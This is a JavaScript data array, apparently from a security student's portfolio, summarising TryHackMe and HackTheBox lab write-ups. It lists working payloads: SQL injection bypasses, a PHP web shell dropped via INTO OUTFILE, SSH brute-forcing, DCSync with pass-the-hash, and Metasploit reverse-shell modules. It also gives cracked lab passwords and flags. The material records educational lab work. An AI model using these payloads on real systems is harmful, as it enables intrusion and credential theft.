const writeupsData = [
  {
    id: "basic-pentesting",
    title: "Basic Pentesting",
    platform: "TryHackMe",
    category: "Penetration Testing & PrivEsc",
    date: "2026-12-19",
    achievementUrl:
      "https://tryhackme.com/room/basicpentestingjt?utm_campaign=social_share&utm_medium=social&utm_content=share-completed-room&utm_source=copy&share_date=2026-12-19&sharerId=64c3833c7267cf005597bec1",
    pdfUrl:
      "https://drive.google.com/file/d/16hX17e02CHJjMS-pdBHJdPXZw6IdPZ_V/view?usp=drive_link",
    summary:
      "Full black-box compromise of target 10.48.179.180 from an unauthenticated external position to root. Chained port/service discovery, web directory fuzzing, sensitive developer notes, anonymous SMB enumeration, online SSH brute-forcing, world-readable private key exfiltration, offline passphrase cracking, and plaintext credential discovery in a sudo-privileged account.",
    tools: [
      "Nmap",
      "Gobuster",
      "smbclient",
      "Hydra",
      "SSH",
      "ssh2john",
      "John the Ripper",
    ],
    techniques: [
      "Port & Service Discovery",
      "Web Directory Enumeration",
      "Anonymous SMB Share Enumeration",
      "Online SSH Brute-Forcing (Hydra)",
      "SSH Private Key Exfiltration",
      "Offline Key Passphrase Cracking",
      "Privilege Escalation via Sudo & Plaintext Backup",
    ],
    keyFindings: [
      {
        task: "Port & Service Discovery",
        objective: "Map exposed network services and versions on 10.48.179.180.",
        payload: "nmap -sV 10.48.179.180",
        result:
          "Open ports: 22 (OpenSSH 8.2p1), 80 (Apache 2.4.41), 139/445 (Samba 4.6.2), 8009 (Apache Jserv 1.3), 8080 (Apache Tomcat 9.0.7).",
      },
      {
        task: "Web Enumeration (/development)",
        objective:
          "Discover hidden directories and inspect exposed developer notes.",
        payload:
          "gobuster dir -u http://10.48.179.180 -w /usr/share/wordlists/dirb/common.txt -t 40",
        result:
          "Found /development/ with directory listing enabled. dev.txt noted Apache Struts 2.5.12 and SMB setup; j.txt revealed user 'J' had a weak, easily cracked password.",
      },
      {
        task: "Anonymous SMB Share Inspection",
        objective:
          "List and read unauthenticated SMB shares to confirm valid usernames.",
        payload:
          "smbclient -L //10.48.179.180/ -N && smbclient //10.48.179.180/Anonymous -N",
        result:
          "Retrieved staff.txt signed by 'Kay' addressing 'Jan', confirming local usernames: jan and kay.",
      },
      {
        task: "Initial Foothold (SSH Brute-Force)",
        objective:
          "Recover user jan's weak SSH password and establish a remote shell.",
        payload:
          "hydra -l jan -P /usr/share/wordlists/rockyou.txt -t 4 10.48.179.180 ssh",
        result:
          "Credentials: jan:armando | Shell opened as uid=1001(jan) on Ubuntu 20.04.6 LTS.",
      },
      {
        task: "Privilege Escalation (SSH Key & Passphrase Cracking)",
        objective:
          "Locate a readable private key for kay, crack its passphrase offline, and authenticate.",
        payload:
          "ssh2john id_rsa > /tmp/hash.txt && john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/hash.txt",
        result:
          "/home/kay/.ssh/id_rsa was world-readable (-rw-r--r--). Cracked passphrase: beeswax | Logged in as uid=1000(kay) in group 27(sudo).",
      },
      {
        task: "Root Access (Plaintext Password Backup)",
        objective: "Locate credentials enabling full sudo elevation to root.",
        payload: "cat /home/kay/pass.bak",
        result:
          "Password: heresareallystrongpasswordthatfollowsthepasswordpolicy$$ (grants full root via sudo -i).",
      },
    ],
    challengesAndResolutions: [
      "Confirmed jan lacked sudo privileges via 'sudo -l'; pivoted to local filesystem enumeration and discovered kay's world-readable SSH private key.",
      "Bypassed SSH key encryption by converting id_rsa with ssh2john and cracking the weak passphrase (beeswax) offline with John the Ripper in under a second.",
      "Documented 8 total findings (overall risk: Critical) with prioritized remediation steps—including pam_pwquality password policies, chmod 700/600 on ~/.ssh and id_rsa, disabling SMB anonymous access, Options -Indexes on Apache, and patching Struts 2.5.12 / Tomcat 9.0.7 / AJP 8009.",
    ],
  },
  {
    id: "sql-injection-fundamentals",
    title: "SQL Injection Fundamentals",
    platform: "HackTheBox",
    category: "Web Exploitation",
    date: "2026-11-12",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/33",
    pdfUrl:
      "https://drive.google.com/file/d/1eh22skwlo2tqTk_1k8pDiEyKPdbZbvaH/view?usp=drive_link",
    summary:
      "Comprehensive walkthrough covering relational database interaction, authentication bypasses via query logic subversion and comment truncation, UNION-based enumeration via INFORMATION_SCHEMA, file reading with LOAD_FILE(), and remote code execution by deploying a PHP web shell via INTO OUTFILE.",
    tools: ["MySQL / MariaDB", "Burp Suite", "OpenVPN", "cURL", "Linux CLI"],
    techniques: [
      "Authentication Bypass (OR & Comment Truncation)",
      "UNION-Based SQL Injection",
      "INFORMATION_SCHEMA Enumeration",
      "Arbitrary File Read (LOAD_FILE)",
      "Remote Code Execution (INTO OUTFILE Web Shell)",
    ],
    keyFindings: [
      {
        task: "Subverting Query Logic",
        objective: "Log in as user 'tom' to retrieve the flag.",
        payload: `" OR username='tom' #`,
        result: "202a1d1a8b195d5e9a57e434cc16000c",
      },
      {
        task: "Using Comments",
        objective: "Log in as the user with ID 5 to retrieve the flag.",
        payload: `x') OR id=5 -- `,
        result: "cdad9ecdf6f14b45ff5c4de32909caec",
      },
      {
        task: "Database Enumeration",
        objective: "Extract password hash for 'newuser' in 'ilfreight.users'.",
        payload: `' UNION SELECT 1, username, password, 4 FROM ilfreight.users WHERE username='newuser' -- -`,
        result: "9da2c9bcdf39d8610954e0e11ea8f45f",
      },
      {
        task: "Reading Files",
        objective: "Read imported PHP config file to obtain database password.",
        payload: `cn' UNION SELECT 1, LOAD_FILE("/var/www/html/config.php"), 3, 4-- -`,
        result: "dB_pAssword_iS_flag!",
      },
      {
        task: "Writing Files",
        objective:
          "Write a PHP web shell via INTO OUTFILE and retrieve the system flag.",
        payload: `<?php system($_REQUEST[0]); ?>`,
        result: "d2b5b27ae688b6a0f1d21b7d3a0798cd",
      },
      {
        task: "Skills Assessment - chattr GmbH",
        objective:
          "Extract admin password hash, identify Nginx web root, and achieve RCE.",
        payload: `cn') union select "", '<?php system($_REQUEST[0]); ?>', "", "" into outfile '/var/www/chattr-prod/shell.php'-- -`,
        result:
          "Web root: /var/www/chattr-prod | Flag: 061b1aeb94dec6bf5d9c27032b3c1d8d",
      },
    ],
    challengesAndResolutions: [
      "HTTPS proxy timeouts in Burp Suite resolved by verifying 127.0.0.1:8080 listener settings and toggling FoxyProxy/intercept states.",
      "Rigid login query constraints bypassed by pivoting to parameter-reflected UNION SELECT injections in the authenticated chat search endpoint (/index.php?q=...).",
      "Column count mismatches isolated using incremental numeric UNION SELECT payloads (1, 2, 3, 4) before querying INFORMATION_SCHEMA.",
    ],
  },
  {
    id: "sweettooth-inc",
    title: "Sweettooth Inc.",
    platform: "TryHackMe",
    category: "Penetration Testing & PrivEsc",
    date: "2026-11-12",
    achievementUrl: "https://tryhackme.com/room/sweettoothinc",
    pdfUrl: "https://drive.google.com/file/d/1De1WE1_pZEtaSBBa8YZVwrohQAqlxHAO/view?usp=drive_link",
    summary:
      "End-to-end penetration test of a containerized Linux environment, chaining InfluxDB 1.3.0 authentication bypass (CVE-2019-20933) with credential extraction, SSH local port forwarding, Docker socket abuse, and host filesystem escape.",
    tools: [
      "Nmap",
      "InfluxDB",
      "CVE-2019-20933",
      "SSH Tunneling",
      "Docker",
      "socat",
    ],
    techniques: [
      "Non-Standard Service Enumeration",
      "InfluxDB Auth Bypass (CVE-2019-20933)",
      "Plaintext Credential Extraction",
      "SSH Local Port Forwarding",
      "Docker Socket Exposure & Container Escape",
    ],
    keyFindings: [
      {
        task: "Service Enumeration",
        objective: "Identify exposed non-standard services on the target host.",
        payload: "nmap -p- -sV <target-ip>",
        result: "Discovered SSH on port 2222 and InfluxDB 1.3.0 on port 8086.",
      },
      {
        task: "InfluxDB Exploitation (CVE-2019-20933)",
        objective:
          "Leak valid usernames and bypass authentication to query sensor and credential databases.",
        payload: "GET /debug/requests -> Forge JWT for CVE-2019-20933",
        result:
          "Extracted plaintext SSH credentials from the creds database and pivoted into the container.",
      },
      {
        task: "Docker Socket Escape",
        objective:
          "Leverage exposed Docker API to spawn a privileged container and mount the host filesystem.",
        payload: "ssh -L 8080:127.0.0.1:8080 ... (DOCKER_API_VERSION=1.38)",
        result:
          "Discovered socat forwarding /var/run/docker.sock to TCP 8080; mounted /dev/xvda1 to escape to the host as root.",
      },
    ],
    challengesAndResolutions: [
      "Standard SSH and web scans missed services running on high ports; resolved via full port enumeration.",
      "Docker client API version mismatch resolved by explicitly setting DOCKER_API_VERSION=1.38 before invoking container creation commands.",
    ],
  },
  {
    id: "l2-mac-flooding-arp-spoofing",
    title: "L2 MAC Flooding & ARP Spoofing",
    platform: "TryHackMe",
    category: "Network Security",
    date: "2026-11-03",
    achievementUrl:
      "https://tryhackme.com/room/layer2?utm_campaign=social_share&utm_medium=social&utm_content=room&utm_source=copy&sharerId=64c3833c7267cf005597bec1",
    pdfUrl:
      "https://drive.google.com/file/d/1m3LS_GTlJ4qrI5-yzIq3bzSWorR9LCY1/view?usp=drive_link",
    summary:
      "Hands-on Data Link Layer exploitation covering dual-homed subnet discovery, passive sniffing limitations on switched networks, switch CAM table exhaustion via MAC flooding, ARP cache poisoning for MITM credential harvesting, and real-time TCP payload modification using custom Ettercap filters.",
    tools: [
      "Nmap",
      "tcpdump",
      "Wireshark",
      "macof",
      "Ettercap",
      "etterfilter",
      "Netcat",
      "cURL",
    ],
    techniques: [
      "Layer 2 Network Discovery",
      "Switch CAM Table Exhaustion (MAC Flooding)",
      "ARP Cache Poisoning (MITM)",
      "HTTP Basic Auth Interception",
      "Inline TCP Payload Manipulation (Etterfilter)",
    ],
    keyFindings: [
      {
        task: "MAC Flooding Interception",
        objective:
          "Overflow switch CAM table to sniff ICMP traffic between Alice and Bob.",
        payload: "macof -i eth1",
        result:
          "Intercepted 1379-byte ICMP packets (1337-byte data payload) between 192.168.12.1 and 192.168.12.2.",
      },
      {
        task: "MITM Sniffing & Credential Extraction",
        objective:
          "Poison ARP caches to intercept HTTP Basic Auth credentials and reverse shell traffic.",
        payload: "ettercap -T -i eth1 -M arp",
        result:
          "Credentials: admin:s3cr3t_P4zz | user.txt Flag: THM{wh0s_$n!ff1ng_0ur_cr3ds}",
      },
      {
        task: "MITM Packet Manipulation",
        objective:
          "Compile an Ettercap filter to replace 'whoami' in TCP port 4444 traffic with a Go reverse shell.",
        payload:
          "etterfilter whoami.ecf -o whoami.ef && ettercap -T -i eth1 -M arp /192.168.12.10// /192.168.12.20// -F whoami.ef",
        result: "root.txt Flag: THM{wh4t_an_ev1l_M!tM_u_R}",
      },
    ],
    challengesAndResolutions: [
      "Switch port isolation prevented passive tcpdump sniffing of third-party unicast frames; bypassed using macof CAM flooding and ettercap ARP spoofing.",
      "Target ARP reply validation blocked initial poisoning attempts in Task 6, demonstrating host-level ARP hardening before pivoting to unhardened Ubuntu targets.",
      "Local firewall rules blocked incoming reverse shell callbacks until disabled via ufw disable.",
    ],
  },
  {
    id: "wifi-hacking-101",
    title: "WiFi Hacking 101",
    platform: "TryHackMe",
    category: "Wireless Security",
    date: "2026-11-02",
    achievementUrl:
      "https://tryhackme.com/room/wifihacking101?utm_campaign=social_share&utm_medium=social&utm_content=room&utm_source=copy&sharerId=64c3833c7267cf005597bec1",
    pdfUrl:
      "https://drive.google.com/file/d/1TnIdGhb_JzxDl_AGGwvenFrYVBFpNwQp/view?usp=drive_link",
    summary:
      "Foundational WPA/WPA2-Personal security assessment covering wireless monitor mode setup, 4-way handshake capture parameters, HCCAPX conversion for GPU acceleration, and offline dictionary cracking with aircrack-ng.",
    tools: ["airmon-ng", "airodump-ng", "aircrack-ng", "wpaclean", "Hashcat"],
    techniques: [
      "Wireless Monitor Mode Configuration",
      "4-Way Handshake Capture",
      "Offline WPA/WPA2-PSK Dictionary Attack",
      "HCCAPX Format Conversion",
    ],
    keyFindings: [
      {
        task: "Monitor Mode & Packet Capture",
        objective:
          "Identify commands and flags to capture targeted BSSID handshakes.",
        payload: "airmon-ng check kill && airmon-ng start wlan0",
        result:
          "Monitor interface: wlan0mon | Capture flags: --bssid, --channel, -w",
      },
      {
        task: "Offline Handshake Cracking",
        objective:
          "Crack the WPA2-PSK pre-shared key from the captured handshake using rockyou.txt.",
        payload:
          "aircrack-ng -b 02:1A:11:FF:D9:BD -w /usr/share/wordlists/rockyou.txt capture.cap",
        result: "greeneggsandham",
      },
    ],
    challengesAndResolutions: [
      "Resolved missing rockyou.txt errors by decompressing /usr/share/wordlists/rockyou.txt.gz with gunzip.",
      "Addressed lack of native wireless adapters inside virtualized environments by analyzing hardware passthrough requirements and performing offline capture cracking.",
    ],
  },
  {
    id: "attacking-web-applications-with-ffuf",
    title: "Attacking Web Applications with ffuf",
    platform: "HackTheBox",
    category: "Web Reconnaissance",
    date: "2026-10-26",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/54",
    pdfUrl:
      "https://drive.google.com/file/d/1ilkbYP8-Hz1xP0FTex0uRMaJZtiylaHI/view?usp=drive_link",
    summary:
      "Automated web attack-surface enumeration using ffuf, covering directory and recursive scanning, file extension identification, virtual host discovery via Host header injection, and GET/POST parameter and value fuzzing.",
    tools: ["ffuf", "SecLists", "cURL", "Bash"],
    techniques: [
      "Directory & Recursive Fuzzing",
      "File Extension Enumeration",
      "Public Sub-domain & Virtual Host (VHost) Fuzzing",
      "GET & POST Parameter Discovery",
      "Parameter Value Brute-Forcing",
    ],
    keyFindings: [
      {
        task: "Directory & Page Fuzzing",
        objective: "Enumerate hidden directories and PHP pages under /blog.",
        payload:
          "ffuf -w directory-list-2.3-small.txt:FUZZ -u http://154.57.164.71:42993/blog/FUZZ.php",
        result:
          "Discovered /forum and /blog/home.php | Flag: HTB{bru73_f0r_c0mm0n_p455w0rd5}",
      },
      {
        task: "Recursive Fuzzing",
        objective:
          "Traverse subdirectories automatically to locate hidden PHP endpoints.",
        payload:
          "ffuf -w directory-list-2.3-small.txt:FUZZ -u http://154.57.164.71:42993/FUZZ -recursion -recursion-depth 1 -e .php -v",
        result: "Found /forum/flag.php | Flag: HTB{fuzz1n6_7h3_w3b!}",
      },
      {
        task: "Sub-domain & VHost Fuzzing",
        objective:
          "Discover hidden subdomains and virtual hosts on inlanefreight.com and academy.htb.",
        payload:
          "ffuf -w subdomains-top1million-5000.txt:FUZZ -u http://academy.htb:42993/ -H 'Host: FUZZ.academy.htb' -fs 986",
        result:
          "Subdomain: customer.inlanefreight.com | VHost: test.academy.htb",
      },
      {
        task: "Parameter & Value Fuzzing",
        objective:
          "Identify accepted GET/POST parameters and brute-force valid ID values.",
        payload:
          "ffuf -w ids.txt:FUZZ -u http://admin.academy.htb:42993/admin/admin.php -X POST -d 'id=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -fs 768",
        result: "Parameter: user, id=73 | Flag: HTB{p4r4m373r_fuzz1n6_15_k3y!}",
      },
      {
        task: "Skills Assessment - Web Fuzzing",
        objective:
          "Chain VHost, extension, recursive, and parameter value fuzzing on academy.htb.",
        payload:
          "ffuf -w names.txt:FUZZ -u http://faculty.academy.htb:43076/courses/linux-security.php7 -X POST -d 'username=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -fs 781",
        result:
          "VHosts: archive, test, faculty | Extensions: .php, .phps, .php7 | Payload: username=harry | Flag: HTB{w3b_fuzz1n6_m4573r}",
      },
    ],
    challengesAndResolutions: [
      "Eliminated false positives from wordlist license headers by adding the -ic (ignore comments) flag.",
      "Filtered catch-all default HTTP 200 responses by measuring baseline byte counts via curl | wc -c and applying -fs response size filters.",
      "Discovered hidden POST parameters missed by GET scans by switching to -X POST with application/x-www-form-urlencoded headers.",
    ],
  },
  {
    id: "attacktive-directory",
    title: "Attacktive Directory",
    platform: "TryHackMe",
    category: "Active Directory Exploitation",
    date: "2026-10-16",
    achievementUrl:
      "https://tryhackme.com/room/attacktivedirectory?utm_campaign=social_share&utm_medium=social&utm_content=share-completed-room&utm_source=copy&sharerId=64c3833c7267cf005597bec1",
    pdfUrl:
      "https://drive.google.com/file/d/14Yq7ZhmvZhrJN3gQL2c9RBJrbxUIrBCw/view?usp=drive_link",
    summary:
      "End-to-end Active Directory domain compromise from an unauthenticated perspective, chaining Kerberos username enumeration, AS-REP Roasting, SMB share credential extraction, DCSync NTDS.dit dumping, and Pass the Hash administrative access.",
    tools: [
      "Nmap",
      "enum4linux",
      "Kerbrute",
      "Impacket (GetNPUsers.py, secretsdump.py)",
      "Hashcat",
      "smbclient",
      "Evil-WinRM",
    ],
    techniques: [
      "SMB & NetBIOS Enumeration",
      "Kerberos User Enumeration",
      "AS-REP Roasting (Mode 18200)",
      "SMB Share Enumeration & Base64 Decoding",
      "DCSync Attack (DRSUAPI)",
      "Pass the Hash (PtH)",
    ],
    keyFindings: [
      {
        task: "Kerberos Enumeration & AS-REP Roasting",
        objective:
          "Enumerate valid domain users and extract/crack AS-REP ticket hashes for accounts without pre-authentication.",
        payload:
          "GetNPUsers.py spookysec.local/ -usersfile userlist.txt -no-pass -dc-ip 10.49.177.96",
        result:
          "Cracked svc-admin password: Management2005 | Flag: TryHackMe{K3rb3r0s_Pr3_4uth}",
      },
      {
        task: "SMB Share Inspection",
        objective:
          "Enumerate accessible SMB shares as svc-admin and extract backup credentials.",
        payload:
          "smbclient //10.48.167.235/backup -U 'spookysec.local\\svc-admin'",
        result:
          "Decoded backup_credentials.txt: backup@spookysec.local:backup2517860 | Flag: TryHackMe{B4ckM3UpSc0tty!}",
      },
      {
        task: "DCSync & Pass the Hash",
        objective:
          "Dump NTDS.dit hashes using backup replication rights and authenticate as Domain Administrator.",
        payload:
          "secretsdump.py spookysec.local/backup:backup2517860@10.48.167.235 && evil-winrm -i 10.48.167.235 -u Administrator -H 0e0363213e37b94221497260b0bcb4fc",
        result:
          "Admin NTLM: 0e0363213e37b94221497260b0bcb4fc | Flag: TryHackMe{4ctiveD1rectoryM4st3r}",
      },
    ],
    challengesAndResolutions: [
      "Overcame HTTP 404 wordlist download errors by generating clean user and password lists locally via heredocs.",
      "Clarified Hashcat candidate output by running --show to isolate the cracked password appended to the Kerberos ticket hash.",
      "Bypassed WinRM access restrictions on the low-privilege svc-admin service account by authenticating directly as Domain Administrator via Pass the Hash.",
    ],
  },
  {
    id: "using-the-metasploit-framework",
    title: "Using the Metasploit Framework",
    platform: "HackTheBox",
    category: "Penetration Testing & Exploitation",
    date: "2026-10-16",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/39",
    pdfUrl:
      "https://drive.google.com/file/d/1BjfNfsBcBpq0yjJ36EINJPujqyD3V62m/view?usp=drive_link",
    summary:
      "End-to-end exploitation and post-exploitation workflows using Metasploit Framework (msfconsole), covering vulnerability matching, staged vs. inline payloads, backgrounded session management, local privilege escalation, and in-memory credential dumping via Meterpreter/Kiwi.",
    tools: [
      "Metasploit Framework (msfconsole)",
      "Meterpreter",
      "Kiwi (Mimikatz)",
      "Nmap",
      "cURL",
      "MSFVenom",
    ],
    techniques: [
      "MS17-010 EternalRomance SMB Exploitation",
      "Web Application RCE (Apache Druid, elFinder, FortiLogger)",
      "Session Backgrounding & Local Privilege Escalation (CVE-2021-3156)",
      "Process Migration (lsass.exe)",
      "In-Memory SAM Hash Dumping (Kiwi)",
    ],
    keyFindings: [
      {
        task: "Modules - EternalRomance",
        objective:
          "Exploit MS17-010 on Windows Server and retrieve Administrator's flag.txt.",
        payload:
          "use exploit/windows/smb/ms17_010_psexec (PAYLOAD windows/shell/reverse_tcp)",
        result: "HTB{MSF-W1nD0w5-3xPL01t4t10n}",
      },
      {
        task: "Payloads - Apache Druid RCE",
        objective:
          "Exploit Apache Druid 0.20.0 on port 8888 to retrieve /root/flag.txt.",
        payload: "use exploit/linux/http/apache_druid_js_rce",
        result: "HTB{MSF_Expl01t4t10n}",
      },
      {
        task: "Sessions & Local Privilege Escalation",
        objective:
          "Exploit elFinder 2.1.53 as www-data, then escalate to root via Sudo Baron Samedit (CVE-2021-3156).",
        payload:
          "use exploit/linux/http/elfinder_archive_cmd_injection -> use exploit/linux/local/sudo_baron_samedit",
        result:
          "Initial user: www-data | Root Flag: HTB{5e55ion5_4r3_sw33t}",
      },
      {
        task: "Meterpreter & Credential Dumping",
        objective:
          "Exploit FortiLogger 4.4.2.2 as NT AUTHORITY\\SYSTEM, migrate to lsass.exe, and dump SAM hashes.",
        payload:
          "use exploit/windows/http/fortilogger_arbitrary_fileupload -> migrate 612 -> load kiwi -> lsa_dump_sam",
        result: "htb-student NTLM hash: cf3a5525ee9414229e66279623ed5c58",
      },
    ],
    challengesAndResolutions: [
      "Resolved Meterpreter service timeout on MS17-010 by switching to an un-staged command shell payload (windows/shell/reverse_tcp).",
      "Switched to exploit/linux/http/elfinder_archive_cmd_injection after the exiftran connector check reported the target endpoint was not vulnerable.",
      "Resolved hashdump permission errors by migrating the Meterpreter session into lsass.exe (PID 612) and loading the Kiwi extension to run lsa_dump_sam.",
    ],
  },
  {
    id: "threat-intel-tools",
    title: "Threat Intelligence Tools",
    platform: "TryHackMe",
    category: "Blue Team & CTI",
    date: "2026-10-07",
    achievementUrl: "https://tryhackme.com/room/threatinteltools",
    pdfUrl: "https://drive.google.com/file/d/1exFZuB4uHG_QOjsBQIdb0hoyQx7AM8TS/view?usp=drive_link",
    summary:
      "Applied Cyber Threat Intelligence (CTI) triage workflows across strategic, tactical, operational, and technical tiers to investigate phishing emails, network indicators, and malicious attachments.",
    tools: [
      "UrlScan.io",
      "Abuse.ch",
      "PhishTool",
      "Thunderbird",
      "Cisco Talos",
      "VirusTotal",
      "MalwareBazaar",
    ],
    techniques: [
      "Domain & ASN Telemetry Analysis",
      "IoC Cross-Referencing & JA3 Fingerprinting",
      "RFC 822 Email Header Dissection",
      "Malicious Attachment Hash Attribution",
    ],
    keyFindings: [
      {
        task: "Domain & URL Triage",
        objective:
          "Inspect suspicious URLs and map domain infrastructure without direct interaction.",
        payload: "UrlScan.io domain lookup",
        result:
          "Interpreted registrar details, ASNs, redirects, and Cisco Umbrella rankings.",
      },
      {
        task: "Phishing Header & Attachment Analysis",
        objective:
          "Trace SMTP hops from raw email headers and attribute suspicious attachments.",
        payload: "Thunderbird header view + SHA-256 hash lookup",
        result:
          "Defanged originating IPs, verified reputation in Cisco Talos, and cross-checked hashes in VirusTotal and MalwareBazaar.",
      },
    ],
    challengesAndResolutions: [
      "Correlated findings across multiple Abuse.ch feeds (ThreatFox, SSL Blacklist, URLhaus, and Feodo Tracker) to reduce false positives and confirm malicious infrastructure.",
    ],
  },
  {
    id: "vulnerability-assessment",
    title: "Vulnerability Assessment",
    platform: "HackTheBox",
    category: "Vulnerability Management",
    date: "2026-10-06",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/108",
    pdfUrl:
      "https://drive.google.com/file/d/1ihOsiOzeMBWmZLLeW1-5a-5X6qk9lLRx/view?usp=drive_link",
    summary:
      "Structured vulnerability management lifecycle covering CVSS v3.1 and DREAD risk scoring, CVE/OVAL standards, scan tuning to avoid production outages, and authenticated assessments using Tenable Nessus and Greenbone OpenVAS.",
    tools: [
      "Tenable Nessus",
      "Greenbone OpenVAS (GVM)",
      "vnstat",
      "openvasreporting",
    ],
    techniques: [
      "Authenticated Windows & Linux Vulnerability Scanning",
      "CVSS v3.1 & DREAD Risk Prioritization",
      "Plugin ID Filtering & False Positive Management",
      "Scan Performance Throttling & Safe Checks",
    ],
    keyFindings: [
      {
        task: "Nessus Skills Assessment (Windows Server)",
        objective:
          "Perform authenticated scan on 172.16.16.100 to identify accessible shares and critical/high vulnerabilities.",
        payload: "Authenticated Basic Network Scan (172.16.16.100)",
        result:
          "Accessible SMB share: wsus | Critical Plugin #156032: Apache Log4j Unsupported Version | High Plugin #26925: VNC Server Unauthenticated Access (Port 5900)",
      },
      {
        task: "OpenVAS Skills Assessment (Linux Server)",
        objective:
          "Perform authenticated Full and Fast scan on 172.16.16.160 to fingerprint OS and service flaws.",
        payload: "Authenticated Full and Fast Scan (172.16.16.160)",
        result:
          "OS: Ubuntu 18.04 | Port 21: Anonymous FTP Login Reporting | Port 80: Cleartext Transmission of Sensitive Information via HTTP",
      },
    ],
    challengesAndResolutions: [
      "Used the in-dropdown search inside Nessus filters to quickly locate and isolate findings by exact Plugin ID (e.g., 26925).",
      "Navigated from the high-level OpenVAS report overview into the timestamped scan run to access tabbed Operating Systems, Hosts, and Results views.",
    ],
  },
  {
    id: "owasp-top-ten-2025",
    title: "OWASP Top Ten (2025)",
    platform: "TryHackMe",
    category: "Web Exploitation",
    date: "2026-10-04",
    achievementUrl: "https://tryhackme.com/room/owasptopten2025one",
    pdfUrl: "https://drive.google.com/file/d/12wdsYpZ7qQeifciEgPutxGAP0DOjz6AT/view?usp=drive_link",
    summary:
      "Practical security analysis across three core OWASP Top 10 (2025) domains: IAAA Failures (A01, A07, A09), Application Design Flaws (AS02, AS03, AS04, AS06), and Insecure Data Handling (A04, A05, A08).",
    tools: ["Firefox DevTools", "Gobuster", "Python", "Pickle", "Jinja2"],
    techniques: [
      "IDOR & Auth Failure Exploitation",
      "HTTP Access Log Forensics",
      "Cryptographic Misconfiguration (AES-128-ECB)",
      "Server-Side Template Injection (SSTI)",
      "Insecure Deserialization (Python Pickle)",
    ],
    keyFindings: [
      {
        task: "IAAA Failures & Log Analysis",
        objective:
          "Exploit access control gaps and trace brute-force attempts in server logs.",
        payload: "IDOR parameter tampering & username case-sensitivity checks",
        result:
          "Bypassed authorization controls and reconstructed post-exploitation timelines from HTTP access logs.",
      },
      {
        task: "Insecure Design & Client-Side Secrets",
        objective:
          "Trigger debug tracebacks and recover exposed cryptographic material.",
        payload: "HTTP method tampering & JS inspection",
        result:
          "Recovered hardcoded AES-128-ECB keys from client-side JavaScript and enumerated unauthenticated API endpoints with Gobuster.",
      },
      {
        task: "SSTI & Insecure Deserialization",
        objective:
          "Achieve code execution via template evaluation and serialized payloads.",
        payload: "Jinja2 SSTI & crafted Python pickle payload",
        result:
          "Demonstrated remote code execution impact from unsanitized template rendering and untrusted deserialization.",
      },
    ],
    challengesAndResolutions: [
      "Bypassed HTTP method restrictions to inspect legacy utility modules and trigger verbose production debug tracebacks.",
    ],
  },
  {
    id: "intro-to-web-applications",
    title: "Introduction to Web Applications",
    platform: "HackTheBox",
    category: "Web Reconnaissance",
    date: "2026-09-25",
    achievementUrl: "https://academy.hackthebox.com/achievement/2464323/75",
    pdfUrl: "https://drive.google.com/file/d/1A3p5CxPB2eduYyHlYPN8eCvi7qM5zai4/view?usp=drive_link",
    summary:
      "Explored modern web architectures (front-end, back-end stacks, SQL/NoSQL databases, REST/SOAP APIs) and mapped common design flaws to client- and server-side vulnerabilities.",
    tools: ["cURL", "HTML/CSS/JS", "NVD / CVSS", "REST APIs"],
    techniques: [
      "Source Code Inspection",
      "HTML Injection & DOM-Based XSS",
      "REST/SOAP API Parameter Manipulation",
      "CVE & CVSS Vulnerability Classification",
    ],
    keyFindings: [
      {
        task: "Client-Side Inspection & Injection",
        objective:
          "Identify exposed credentials and demonstrate unsafe DOM rendering.",
        payload: "cURL source inspection & .innerHTML payload injection",
        result:
          "Discovered plaintext credentials inside HTML comments and demonstrated HTML Injection and DOM-based XSS cookie retrieval.",
      },
      {
        task: "Architecture & CVE Analysis",
        objective:
          "Map back-end stacks and score historical critical vulnerabilities.",
        payload: "NVD / CVSS v2.0 evaluation",
        result:
          "Classified CVE-2014-6271 (Shellshock) and evaluated CVSS scoring for CVE-2017-0144 (EternalBlue).",
      },
    ],
    challengesAndResolutions: [
      "Validated how unsafe .innerHTML sinks turn benign front-end rendering into executable client-side injection vectors.",
    ],
  },
  {
    id: "passive-reconnaissance",
    title: "Passive Reconnaissance",
    platform: "TryHackMe",
    category: "Reconnaissance & OSINT",
    date: "2026-09-25",
    achievementUrl: "https://tryhackme.com/room/passiverecon",
    pdfUrl: "https://drive.google.com/file/d/1dRQH6ySDtE7LMj2vtJPJeq0_yLDw2m4h/view?usp=drive_link",
    summary:
      "Gathered intelligence on internet-facing assets strictly through public third-party repositories without sending direct network packets to target perimeters.",
    tools: ["WHOIS", "dig", "nslookup", "DNSDumpster", "Shodan.io"],
    techniques: [
      "WHOIS Registrar Enumeration",
      "DNS Record Querying (A, MX, TXT, NS)",
      "Subdomain & Asset Mapping (DNSDumpster)",
      "Banner & Exposure Discovery (Shodan)",
    ],
    keyFindings: [
      {
        task: "Domain & DNS Enumeration",
        objective:
          "Extract registrar metadata and authoritative DNS records passively.",
        payload: "whois / dig / nslookup queries",
        result:
          "Enumerated nameservers, mail exchangers, and TXT records without touching the target directly.",
      },
      {
        task: "Infrastructure Mapping",
        objective:
          "Map exposed subdomains and service banners via third-party aggregators.",
        payload: "DNSDumpster & Shodan.io searches",
        result:
          "Identified publicly indexed subdomains, service banners, and global server distributions.",
      },
    ],
    challengesAndResolutions: [
      "Distinguished strictly passive OSINT lookups from active reconnaissance techniques to remain stealthy during scoping.",
    ],
  },
  {
    id: "python-basics",
    title: "Python Basics",
    platform: "TryHackMe",
    category: "Scripting & Fundamentals",
    date: "2026-09-25",
    achievementUrl: "https://tryhackme.com/room/pythonbasics",
    pdfUrl: "https://drive.google.com/file/d/1BEKtbZIvvp-zoBE2LVe_t2iRFVRsI6gX/view?usp=drive_link",
    summary:
      "Foundational Python programming for security automation, covering syntax, operators, variables, conditionals, loops, modular functions, and file I/O.",
    tools: ["Python 3"],
    techniques: [
      "Conditional Branching & Loops",
      "Modular Function Design",
      "Local File I/O Operations",
    ],
    keyFindings: [
      {
        task: "Automation Scripts",
        objective:
          "Build small CLI utilities applying core control flow and file handling.",
        payload: "Python 3 scripts (shipping calculator, BTC alert, file reader)",
        result:
          "Implemented threshold alerting logic and safe local file stream reading with open() and close().",
      },
    ],
    challengesAndResolutions: [
      "Structured scripts into reusable functions with explicit resource cleanup to build habits for larger security tooling.",
    ],
  },
